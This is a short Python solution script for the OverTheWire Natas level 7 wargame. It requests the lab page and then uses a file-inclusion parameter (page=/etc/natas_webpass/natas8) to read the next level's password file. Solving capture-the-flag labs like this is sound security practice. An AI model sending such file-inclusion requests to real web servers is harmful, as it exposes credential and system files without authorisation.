import requests

def inspect():
    url = "http://natas7.natas.labs.overthewire.org"
    auth = ("natas7", "<password>")
    response = requests.get(url=url, auth=auth)
    print(response.text)

    response = requests.get(url="http://natas7.natas.labs.overthewire.org/index.php?page=/etc/natas_webpass/natas8", auth=auth)
    print(response.text)


inspect()